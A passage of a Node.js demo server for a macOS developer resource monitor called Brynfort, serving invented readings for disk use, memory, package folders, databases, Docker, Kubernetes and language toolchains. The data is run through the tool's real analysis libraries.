    send(200, { ok: true, msg: roles ? 'Saved for this demo.' : 'Demo mode: nothing was changed.' }); }); return; }
  if (req.method === 'POST') return send(200, { ok: true, msg: 'Demo mode: nothing was changed.' });
  if (url.pathname === '/') return send(200, fs.readFileSync(PAGE, 'utf8'), 'text/html; charset=utf-8');
  if (url.pathname === '/api/stats') return send(200, stats());
  if (url.pathname === '/treemap.js') return send(200, fs.readFileSync(path.join(__dirname, '..', '..', 'lib', 'treemap.js'), 'utf8'), 'text/javascript; charset=utf-8');
  if (url.pathname === '/ask.js') return send(200, fs.readFileSync(path.join(__dirname, '..', '..', 'lib', 'ask.js'), 'utf8'), 'text/javascript; charset=utf-8');
  if (url.pathname === '/diagnose.js') return send(200, fs.readFileSync(path.join(__dirname, '..', '..', 'lib', 'diagnose.js'), 'utf8'), 'text/javascript; charset=utf-8');
  if (url.pathname === '/roles.js') return send(200, fs.readFileSync(path.join(__dirname, '..', '..', 'lib', 'roles.js'), 'utf8'), 'text/javascript; charset=utf-8');
  if (url.pathname === '/brands.js') return send(200, fs.readFileSync(path.join(__dirname, '..', '..', 'lib', 'brands.js'), 'utf8'), 'text/javascript; charset=utf-8');
  if (url.pathname === '/api/disk-map/places') return send(200, PLACES);
  if (url.pathname === '/api/security') return send(200, { ...demoSecurity(), files: { ...demoFileScan(), toLookAt: demoFileScan().job.found.length, serious: demoFileScan().job.found.filter((f) => /^(high|critical)$/.test(f.severity)).length }, incidents: (({ open, total, chain }) => ({ open, total, chainOk: chain.ok }))(demoIncidents()) });
  if (url.pathname === '/api/security/scan-files') return send(200, demoFileScan());
  if (url.pathname === '/api/security/incidents') return send(200, demoIncidents());
  if (url.pathname === '/api/packages') {
    const P = (label, size, days, manager, extra = {}) => ({ dir: `${H}/${label.slice(2)}`, path: `${H}/${label.slice(2)}/node_modules`, label, size, idleDays: days, lastUsed: Date.now() - days * 86400e3, manager, locks: manager ? [{ npm: 'package-lock.json', pnpm: 'pnpm-lock.yaml', yarn: 'yarn.lock' }[manager]] : [], restore: { npm: 'npm ci', pnpm: 'pnpm install', yarn: 'yarn install' }[manager] || 'npm install', restoreIn: null, hint: manager === 'npm' ? 'If npm ci says the lockfile is out of sync with package.json, run npm install instead.' : '', twoLocks: false, blocked: null, ...extra });
    const projects = [P('~/code/shop/web', 820 * MB, 0, 'npm', { blocked: 'Stop the dev server in ~/code/shop/web first; deleting its files while it runs can break it.' }), P('~/code/old-landing', 610 * MB, 210, 'npm'), P('~/code/shop/admin', 540 * MB, 3, 'pnpm'), P('~/Downloads/react-course', 470 * MB, 1300, 'npm', { twoLocks: true, locks: ['package-lock.json', 'yarn.lock'] }), P('~/code/blog', 260 * MB, 120, 'yarn')];
    const idle = projects.filter((p) => p.idleDays >= 90);
    return send(200, { projects, idle, idleSize: idle.reduce((a, p) => a + p.size, 0), total: projects.reduce((a, p) => a + p.size, 0), idleDays: 90, notMeasured: [] });
  }
  if (url.pathname === '/api/explain') return send(200, { warnFreePct: 15, episodes: [
    { from: Date.now() - 95 * MIN, to: Date.now() - 70 * MIN, minFree: 6, causes: [{ mb: 2500, text: 'shop-api started (+1.4 GB)' }, { mb: 1100, text: 'admin (Next.js) started (+1.1 GB, 3.1× its normal)' }, { mb: 1000, text: 'Claude Code grew +1 GB (to 2.5 GB)' }, { mb: 900, text: 'Google Chrome grew +900 MB (to 2.1 GB)' }],
      advice: ['Restart admin (Next.js): it was 3.1× its normal.', 'Type /compact in the biggest Claude session, or start a fresh one.', 'Start only the servers you need at a time: a work profile does it in one click.'], summary: 'shop-api started (+1.4 GB); admin (Next.js) started (+1.1 GB)' },
    { from: Date.now() - 20 * 3600e3, to: Date.now() - 19.8 * 3600e3, minFree: 11, causes: [{ mb: 1400, text: 'Google Chrome grew +1.4 GB (to 3.2 GB)' }], advice: ["Close browser tabs you aren't using."], summary: 'Google Chrome grew +1.4 GB (to 3.2 GB)' }] });
  if (url.pathname === '/api/patterns') return send(200, { days: 9, minDays: 3, keepDays: 14, totalRam: 16 * GB, unusual: [{ id: 'web', label: 'shop-web (Next.js)', rss: 2.6 * GB, normal: 1.38 * GB, days: 9 }],
    limits: [{ id: 'api', name: 'shop-api (Spring Boot)', current: 1024, mb: 1792, why: 'It used at most 1.4 GB (usually up to 1.3 GB) over the last 9 days; this leaves a quarter more room.' },
      { id: 'admin', name: 'admin (Next.js)', current: 1536, mb: 768, why: 'It used at most 590 MB (usually up to 540 MB) over the last 6 days; this leaves a quarter more room.' }],
    profiles: [{ services: ['admin', 'api'], names: ['shop-api (Spring Boot)', 'admin (Next.js)'], why: 'You ran them together on 4 days in the last two weeks.' }],
    usual: [{ key: 'svc:api', name: 'shop-api (Spring Boot)', saved: true, days: 9, p50: 1210 * MB, p95: 1380 * MB, max: 1460 * MB },
      { key: 'svc:web', name: 'shop-web (Next.js)', saved: true, days: 9, p50: 1020 * MB, p95: 1380 * MB, max: 2600 * MB },
      { key: 'svc:admin', name: 'admin (Next.js)', saved: true, days: 6, p50: 410 * MB, p95: 540 * MB, max: 590 * MB },
      { key: 'det:/Users/dev/code/docs-site', name: 'docs-site', saved: false, days: 3, p50: 190 * MB, p95: 240 * MB, max: 260 * MB }],
    hours: [0, 0, 0, 0, 0, 0, 0, 0, 40, 180, 420, 510, 380, 300, 560, 620, 640, 590, 410, 220, 120, 60, 10, 0] });
  if (url.pathname === '/api/disk-map') {
    const root = url.searchParams.get('root');
    if (root && root !== H && root !== DRIVE) return send(200, { error: 'Demo mode: only the home folder and the Backup drive have made-up data.', root });
    const map = demoDiskMap(root || H), sub = url.searchParams.get('path');
    // DEMO_NO_FDA=1 shows what someone without Full Disk Access sees: the last map while it re-measures, minus protected folders
    if (NO_FDA && !root && !sub) Object.assign(map, { notMeasured: ['Desktop', 'Documents', 'Downloads', 'Library/Containers', 'Library/Group Containers', 'Library/Mobile Documents', 'Music', 'Pictures'], cached: true, refreshing: true, scannedAt: Date.now() - 4 * MIN });
    return send(200, sub ? { tree: findNode(map.tree, sub) || { name: path.basename(sub), path: sub, size: 0, children: [] } } : map);
  }
  if (url.pathname === '/api/disk-map/access') return send(200, { needed: NO_FDA, granted: !NO_FDA, launchd: true, app: null, addTo: 'node', brew: false, node: '/usr/local/bin/node', settingsUrl: 'x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles' });
  if (url.pathname === '/api/observe') return send(200, observed(url.searchParams.get('r')));
  if (url.pathname === '/api/range') return send(200, range(url.searchParams.get('r')));
  if (url.pathname === '/api/history') {
    const now = Date.now();
    return send(200, { name: 'next-server (v15.1.0)', group: 'Next.js', growth: 31, samples: Array.from({ length: 120 }, (_, i) => [now - (119 - i) * 5000, (900 + i * 3.4 + 40 * Math.sin(i / 6)) * MB]) });
  }
  if (url.pathname === '/api/databases/log' && url.searchParams.get('of') === 'mysql') return send(200, { ok: true, file: true, last: false, where: '/opt/homebrew/var/mysql/demo-mac.err', ...LOGS.read('mysql', MY_LOG) });
  if (url.pathname === '/api/databases/log') { const pg = url.searchParams.get('of') !== 'redis'; return send(200, { ok: true, file: true, last: false, where: pg ? '/opt/homebrew/var/log/postgresql@16.log' : '/opt/homebrew/var/log/redis.log', ...(() => { const v = LOGS.read(pg ? 'postgres' : 'redis', pg ? PG_LOG : RD_LOG); const W = require('../../lib/databases/watch.js'); v.faults = v.faults.map((f) => ({ ...f, cause: W.cause(f, () => null) || undefined })); return v; })() }); }
  if (url.pathname === '/api/databases') { const v = fixed[url.pathname](), G = (id, x) => require('../../lib/guide/index.js').guide(id, { total: 16 * GB, cpus: 8, linux: false, ...x });
    v.postgres.guide = G('postgres', { shared: '128MB', workMem: '4MB', max: 100, conns: 14, container: false, open: false }); v.redis.guide = G('redis', { max: 0, policy: 'noeviction', used: 3.2 * MB, container: true, open: false }); return send(200, v); }
  if (fixed[url.pathname]) { const v = fixed[url.pathname](); return send(200, v, typeof v === 'string' ? 'text/plain; charset=utf-8' : 'application/json'); }
  send(404, { ok: false, msg: 'not found' });
}).listen(PORT, '127.0.0.1', () => console.log(`Brynfort demo (made-up data) → http://localhost:${PORT}`));

// the Stacks page from made-up readings, judged by the real lib/stacks code (so the demo can't drift from it)
function demoStacks() {
  const S = (m) => require(`../../lib/stacks/${m}.js`);
  const P = (pid, command, rss, extra = {}) => ({ pid, ppid: 1, command, rss, cpu: 0, etime: '02:14:09', mine: true, group: '', ...extra });
  const procs = [
    P(7001, '/opt/homebrew/bin/python3 -m ipykernel_launcher -f /Users/you/Library/Jupyter/runtime/kernel-1.json', 2.3 * GB), P(7002, '/opt/homebrew/bin/python3 -m ipykernel_launcher -f /Users/you/Library/Jupyter/runtime/kernel-2.json', 640 * MB),
    P(7003, '/opt/homebrew/bin/python3 /opt/homebrew/bin/jupyter-lab', 140 * MB),
    P(7010, '/Users/you/code/ml/.venv/bin/python train.py --batch 16', 3.2 * GB, { cpu: 180 }), ...[7011, 7012].map((pid) => P(pid, '/Users/you/code/ml/.venv/bin/python -c from multiprocessing.spawn import spawn_main; spawn_main(tracker_fd=5, pipe_handle=7) --multiprocessing-fork', 420 * MB, { ppid: 7010, cpu: 20 })),
    P(7020, '/Applications/Ollama.app/Contents/Resources/ollama serve', 90 * MB), P(7021, '/Applications/Ollama.app/Contents/Resources/ollama runner --model /Users/you/.ollama/models/blobs/sha256-0 --port 51234', 2.9 * GB, { ppid: 7020 }),
    P(7100, '/Users/you/Library/Android/sdk/emulator/qemu/darwin-aarch64/qemu-system-aarch64 -avd Pixel_8_API_34 -netdelay none', 3.4 * GB),
    P(7200, '/Library/Java/JavaVirtualMachines/jdk-17.jdk/Contents/Home/bin/java -Xmx2g -cp /Users/you/.gradle/wrapper/dists/gradle-8.7-bin/x/gradle-8.7/lib/gradle-launcher-8.7.jar org.gradle.launcher.daemon.bootstrap.GradleDaemon 8.7', 1.1 * GB),
    P(7201, '/Library/Java/JavaVirtualMachines/jdk-21.jdk/Contents/Home/bin/java -cp /Users/you/.gradle/wrapper/dists/gradle-8.10-bin/y/gradle-8.10/lib/gradle-launcher-8.10.jar org.gradle.launcher.daemon.bootstrap.GradleDaemon 8.10', 0.9 * GB),
    P(7300, '/Users/you/.rustup/toolchains/stable-aarch64-apple-darwin/bin/rust-analyzer', 2.1 * GB), P(7301, '/Users/you/.rustup/toolchains/stable-aarch64-apple-darwin/bin/rust-analyzer', 1.6 * GB),
    P(7302, '/Users/you/go/bin/gopls', 480 * MB), P(7303, '/Users/you/go/bin/gopls ** telemetry **', 18 * MB, { ppid: 7302 }),
    P(7304, '/Users/you/.rustup/toolchains/stable-aarch64-apple-darwin/bin/cargo check --workspace --message-format=json', 40 * MB, { ppid: 7300 }), P(7305, '/Users/you/.rustup/toolchains/stable-aarch64-apple-darwin/bin/rustc --crate-name ledger', 620 * MB, { ppid: 7304 }),
    P(7306, 'go run ./cmd/api', 30 * MB), P(7307, '/Users/you/Library/Caches/go-build/go-build4021/b001/exe/api', 95 * MB, { ppid: 7306 }), P(7308, '/Users/you/go/bin/dlv debug --headless --listen=:2345', 40 * MB),
    P(7400, '/Users/you/Library/Developer/CoreSimulator/Devices/AAAAAAAA-BBBB-4CCC-8DDD-EEEEEEEEEEEE/data/Containers/Bundle/Application/x/Shop.app/Shop', 340 * MB, { ppid: 7401 }),
    P(7401, 'launchd_sim /Users/you/Library/Developer/CoreSimulator/Devices/AAAAAAAA-BBBB-4CCC-8DDD-EEEEEEEEEEEE/data/var/run/launchd_bootstrap.plist', 12 * MB), P(7402, '/Library/Developer/CoreSimulator/Volumes/iOS_21F79/RuntimeRoot/System/Library/CoreServices/SpringBoard.app/SpringBoard', 860 * MB, { ppid: 7401 }),
    P(7410, '/Applications/Xcode.app/Contents/MacOS/Xcode', 1.1 * GB), P(7411, '/Applications/Xcode.app/Contents/SharedFrameworks/SourceKit.framework/Versions/A/XPCServices/SourceKitService.xpc/Contents/MacOS/SourceKitService', 920 * MB),
  ];
  const caches = [{ kind: 'Rust build output', project: 'ledger', size: 14.2 * GB }, { kind: 'Rust build output', project: 'cli-tools', size: 6.1 * GB }, { kind: 'Go build cache', size: 3.4 * GB },
    { kind: 'Hugging Face models', size: 21 * GB }, { kind: 'pip cache', size: 2.2 * GB }, { kind: 'uv cache', size: 1.4 * GB }];
  const E = require('../../lib/containers/engine.js'), cid = (n) => String(n).repeat(64).slice(0, 64), hours = (h) => new Date(Date.now() - h * 36e5).toISOString();
  const box = (n, name, image, more = {}) => JSON.stringify({ id: cid(n), name: `/${name}`, state: 'running', start: hours(5), code: 0, image, limit: 0, ...more });
  const shop = (service) => ({ project: 'shop', service, dir: '/Users/you/code/shop' });
  const dockerList = [box('a', 'shop-postgres', 'postgres:16', { ...shop('db'), health: 'healthy', ports: { '5432/tcp': [{ HostIp: '127.0.0.1', HostPort: '5432' }] } }), box('b', 'shop-redis', 'redis:7', shop('cache')), box('c', 'search-es', 'elasticsearch:8.15.0', { limit: 512 * MB }), box('d', 'kind-control-plane', 'kindest/node:v1.31.0'),
    box('e', 'shop-worker', 'shop-worker:dev', { ...shop('worker'), state: 'exited', oom: true, code: 137, start: hours(1), end: hours(0.4), limit: 256 * MB }), ...[1, 2, 3, 4, 5, 6].map((n) => box(n, `old-${n}`, 'node:22', { state: 'exited', end: hours(200) }))].join('\n');
  const dockerStats = [['a', '312MiB', '0.40%'], ['b', '38MiB', '0.20%'], ['c', '470MiB', '4.10%'], ['d', '1.42GiB', '6.00%']].map(([n, m, c]) => `{"id":"${cid(n)}","mem":"${m} / 7.66GiB","cpu":"${c}"}`).join('\n');
  const dockerDf = ['{"Type":"Images","TotalCount":"31","Active":"6","Size":"14.8GB","Reclaimable":"9.1GB (61%)"}', '{"Type":"Containers","TotalCount":"11","Active":"4","Size":"412MB","Reclaimable":"380MB (92%)"}',
    '{"Type":"Local Volumes","TotalCount":"9","Active":"3","Size":"6.2GB","Reclaimable":"2.4GB (38%)"}', '{"Type":"Build Cache","TotalCount":"212","Active":"0","Size":"7.3GB","Reclaimable":"7.3GB"}'].join('\n');
  const pod = (name, hash, c, limit, extra = {}, status = {}) => ({ metadata: { namespace: 'shop', name: `${name}-${hash}-x2kq9`, labels: { 'pod-template-hash': hash }, ownerReferences: [{ kind: 'ReplicaSet', name: `${name}-${hash}`, controller: true }] }, spec: { containers: [{ name: c, resources: limit ? { limits: { memory: limit } } : {} }] },
    status: { phase: 'Running', containerStatuses: [{ name: c, restartCount: 0, state: { running: {} }, ...extra }], ...status } });
  const pods = { items: [pod('api', '7c9d8f6b5', 'api', '256Mi', { restartCount: 4, lastState: { terminated: { reason: 'OOMKilled', exitCode: 137, finishedAt: hours(0.2) } } }), pod('worker', '5f6c7d8e9', 'worker', null), pod('web', '6b7c8d9f0', 'web', '512Mi'),
    pod('search', '8d7c6b5a4', 'search', '6Gi', {}, { phase: 'Pending', containerStatuses: [], conditions: [{ type: 'PodScheduled', status: 'False', reason: 'Unschedulable', message: '0/1 nodes are available: 1 Insufficient memory.', lastTransitionTime: hours(0.3) }] })] };
  const top = 'shop api-7c9d8f6b5-x2kq9 api 120m 241Mi\nshop worker-5f6c7d8e9-x2kq9 worker 40m 388Mi\nshop web-6b7c8d9f0-x2kq9 web 15m 160Mi', KP = require('../../lib/kube/pods.js');
  const runtimes = JSON.stringify({ a: { identifier: '0E8A6C1B-1111-4A3B-9C1D-2E3F4A5B6C7D', version: '16.4', platformIdentifier: 'com.apple.platform.iphonesimulator', sizeBytes: 7.4 * GB, lastUsedAt: '2025-11-02T10:00:00Z', deletable: true },
    b: { identifier: '1F9B7D2C-2222-4B4C-8D2E-3F4A5B6C7D8E', version: '17.5', platformIdentifier: 'com.apple.platform.iphonesimulator', sizeBytes: 7.9 * GB, lastUsedAt: new Date().toISOString(), deletable: true } });
  const booted = JSON.stringify({ devices: { 'com.apple.CoreSimulator.SimRuntime.iOS-17-5': [{ name: 'iPhone 15 Pro', udid: 'AAAAAAAA-BBBB-4CCC-8DDD-EEEEEEEEEEEE', state: 'Booted' }] } });
  const st = stats();
  // JavaScript: two dev servers, an editor with one window, tests, a bundler and a test worker that was left behind
  const nm = '/Users/you/code/shop/web/node_modules', ts = '/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin) --max-old-space-size=3072 /Applications/Visual Studio Code.app/Contents/Resources/app/extensions/node_modules/typescript/lib/tsserver.js';
  const js = [[...st.services, ...st.detected], [P(53110, 'next-server (v15.1.0)', 1310 * MB, { ppid: 53100 }), P(57001, 'node server.js', 290 * MB, { ppid: 56990 }), P(48711, ts, 880 * MB, { ppid: 48820 }), P(48712, ts, 210 * MB, { ppid: 48820 }), P(58001, 'node (vitest 1)', 340 * MB, { ppid: 58000 }), P(58002, 'node (vitest 2)', 310 * MB, { ppid: 58000 }), P(58100, `${nm}/@esbuild/darwin-arm64/bin/esbuild --service=0.25.0 --ping`, 46 * MB, { ppid: 58000 }), P(51200, `node ${nm}/jest-worker/build/workers/processChild.js`, 260 * MB)], true,
    { total: 16 * GB, held: { 3000: [{ pid: 53110, host: '*' }], 4321: [{ pid: 57001, host: '127.0.0.1' }] }, versions: require('../../lib/node/versions.js').judge([{ name: 'docs-site', runs: '20.11.0', wants: { range: '22', file: '.nvmrc' } }]) }];
  const cards = [
    S('index').javaCard(st.jvms, true, st.builds, require('../../lib/java/builds.js').whySeveral(st.builds), [...require('../../lib/java/jdks.js').judge([{ version: '21.0.9', major: 21, vendor: 'Eclipse Adoptium', from: 'SDKMAN', arch: 'aarch64' }, { version: '17.0.17', major: 17, vendor: 'Homebrew', from: 'Homebrew', arch: 'aarch64' }],
      [{ name: 'shop-api', wants: { major: 21, file: '.sdkmanrc' }, runs: 21, compiled: 21, dumps: [] }, { name: 'billing', wants: { major: 25, file: 'pom.xml' }, runs: null, compiled: null, dumps: [] }], String), { lv: '', text: 'Another app the size of shop-api would likely fit.', sub: 'It uses 1.4 GB, and 6.1 GB is available now. A new one can need more while it starts.' }]), S('index').nodeCard(...js),
    S('python').judge({ procs, caches, installed: true, total: 16 * GB, apple: true, quiet: (pids) => (pids[0] === 7002 ? { min: 0, worked: true } : { min: 52, worked: true }), folder: (pid) => ({ 7001: 'churn-study', 7002: 'reports', 7003: 'reports', 7010: 'ml' })[pid] || '', at: new Map([[7003, { ports: [8888], open: [] }]]) }),
    S('localai').judge({ procs, total: 16 * GB, apple: true, installed: true, at: new Map([[7020, { ports: [11434], open: [] }]]), loaded: S('localai').readPs(JSON.stringify({ models: [{ name: 'qwen3:4b', size: 3.1 * GB, size_vram: 3.1 * GB, expires_at: new Date(Date.now() + 4 * 60e3).toISOString(), context_length: 4096 }] })) }),
    S('docker').judge({ state: 'running', lv: 'ok', say: '', info: { id: 'DEMO-ENGINE', version: '27.3.1', mem: 7.66 * GB, os: 'Docker Desktop' }, list: E.readList(dockerList), stats: E.readStats(dockerStats), df: E.readDf(dockerDf, '27.3.1'), seen: new Map() }, { vmRss: 7.1 * GB }),
    S('kube').judge({ installed: true, at: { ok: true, kind: 'kind', context: 'kind-shop' }, pods: KP.parsePods(JSON.stringify(pods)), top: KP.parseTop(top), nodes: [{ name: 'shop-control-plane', mem: 7.66 * GB, tight: false, ready: true }] }),
    S('mobile').judge({ procs, booted: S('mobile').parseBooted(booted), runtimes: S('mobile').parseRuntimes(runtimes), avdRam: { Pixel_8_API_34: 4 * GB }, xcode: true, android: true, total: 16 * GB, close: new Set([7100]), caches: [{ kind: 'Xcode DerivedData', size: 8.4 * GB }], gone: ['iPhone 14', 'iPhone 14 Pro', 'iPad Air'].map((name) => ({ name })) }),
    S('gorust').judge({ procs, caches, gopath: true, installed: true, go: true, mods: 5.2 * GB, dirs: { 7300: '/Users/you/code/ledger', 7301: '/Users/you/code/cli-tools' }, opens: { 7308: ['2345'] }, total: 16 * GB }),
  ];
  const G = (id, x) => require('../../lib/guide/index.js').guide(id, { total: 16 * GB, cpus: 8, linux: false, ...x }), card = (id) => cards.find((c) => c.id === id);
  card('docker').guide = G('docker', { kind: true, vm: 7.66 * GB, app: 'Docker Desktop', running: 4, bare: 2, noCheck: 2, open: [] }); card('java').guide = G('java', { heaps: [{ name: 'shop-api', max: GB }], helpers: [{ name: 'Gradle 8.10 build helper', xmx: '2g' }], debugOpen: [] });
  card('kube').guide = G('kube', { kind: 'kind', context: 'kind-shop', open: false, ...card('kube').known }); delete card('kube').known;
  card('gorust').guide = G('gorust', { gopls: 1, debugOpen: ['2345'] });
  card('mobile').guide = G('mobile', { xcode: true, android: true, emulators: [{ name: 'Pixel_8_API_34', ram: 4 * GB }], on: 2, adb: false, runtimes: [{ size: 7.4 * GB }, { size: 7.9 * GB }] });
  card('python').guide = G('python', { kernels: 2, jupyter: { running: true, open: [] } }); card('localai').guide = G('localai', { running: [7020], open: [], loaded: [{ size: 3.1 * GB, gpu: 3.1 * GB, context: 4096 }] });
  card('node').guide = G('node', S('node').guideFacts(js[0], js[1], js[3]));
  return { t: Date.now(), prefs: {}, cachesMeasured: true, cards, others: [] };
}
